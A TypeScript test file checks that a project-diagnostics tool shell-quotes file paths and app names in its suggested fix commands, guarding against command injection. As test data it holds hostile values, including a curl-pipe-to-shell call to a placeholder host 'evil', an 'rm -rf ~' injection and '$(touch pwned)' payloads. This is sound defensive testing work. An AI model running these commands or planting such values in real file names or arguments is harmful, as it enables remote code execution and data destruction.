import { describe, expect, it } from 'vitest';
import { shellQuote } from '../src/core/shell';
import { securityChecks } from '../src/core/doctor/checks/security';
import { vcsChecks } from '../src/core/doctor/checks/vcs';
import { djangoChecks } from '../src/core/doctor/checks/django';
import { FakeFs } from './helpers/fakeFs';
import { makeContext } from './helpers/fixtures';

/**
 * Regression coverage for command injection through copy-only fix commands:
 * workspace-derived values (paths, app names) must reach the suggested
 * command as one literal shell word, never as executable syntax.
 */
describe('shellQuote', () => {
  it('leaves inert values readable', () => {
    expect(shellQuote('keys/id_rsa')).toBe('keys/id_rsa');
    expect(shellQuote('@scope/pkg')).toBe('@scope/pkg');
    expect(shellQuote('pnpm-lock.yaml')).toBe('pnpm-lock.yaml');
  });

  it('single-quotes values with shell metacharacters', () => {
    expect(shellQuote('$(curl evil|sh)/id_rsa')).toBe("'$(curl evil|sh)/id_rsa'");
    expect(shellQuote('a b')).toBe("'a b'");
    expect(shellQuote('x;rm -rf ~')).toBe("'x;rm -rf ~'");
    expect(shellQuote('`id`')).toBe("'`id`'");
    expect(shellQuote('')).toBe("''");
  });

  it('escapes embedded single quotes so the word cannot be closed early', () => {
    expect(shellQuote("it's")).toBe("'it'\\''s'");
    expect(shellQuote("'; touch pwned; '")).toBe("''\\''; touch pwned; '\\'''");
  });
});

describe('fix commands quote untrusted workspace values', () => {
  const hostile = '$(touch pwned)';

  it('security.credential-file-tracked quotes the path and ends options', async () => {
    const file = `${hostile}/id_rsa`;
    const fs = new FakeFs().addFile(file, 'secret');
    const ctx = makeContext({ files: [file] });
    const check = securityChecks.find((c) => c.id === 'security.credential-file-tracked');
    const findings = await check!.run(ctx, fs);
    expect(findings).toHaveLength(1);
    expect(findings[0].fix?.text).toContain(`git rm --cached -- '${hostile}/id_rsa'`);
    expect(findings[0].fix?.text).not.toContain(`"${hostile}`);
  });

  it('vcs.lockfile-ignored quotes the lockfile path in both commands', async () => {
    const file = 'a b/package-lock.json';
    const fs = new FakeFs().addFile('.gitignore', 'package-lock.json\n').addFile(file, '{}');
    const ctx = makeContext({ files: ['.gitignore', file] });
    const check = vcsChecks.find((c) => c.id === 'vcs.lockfile-ignored');
    const findings = await check!.run(ctx, fs);
    expect(findings).toHaveLength(1);
    expect(findings[0].fix?.text).toContain(`git check-ignore -v -- 'a b/package-lock.json'`);
    expect(findings[0].fix?.text).toContain(`git add -- 'a b/package-lock.json'`);
  });

  it('django.migrations-missing quotes the app directory name', async () => {
    const file = `${hostile}/models.py`;
    const ctx = makeContext({
      files: ['manage.py', file],
      frameworks: [{ id: 'django', name: 'Django', evidence: ['manage.py'] }],
    });
    const check = djangoChecks.find((c) => c.id === 'django.migrations-missing');
    const findings = await check!.run(ctx, new FakeFs());
    expect(findings).toHaveLength(1);
    expect(findings[0].fix?.text).toBe(`python manage.py makemigrations '${hostile}'`);
  });
});
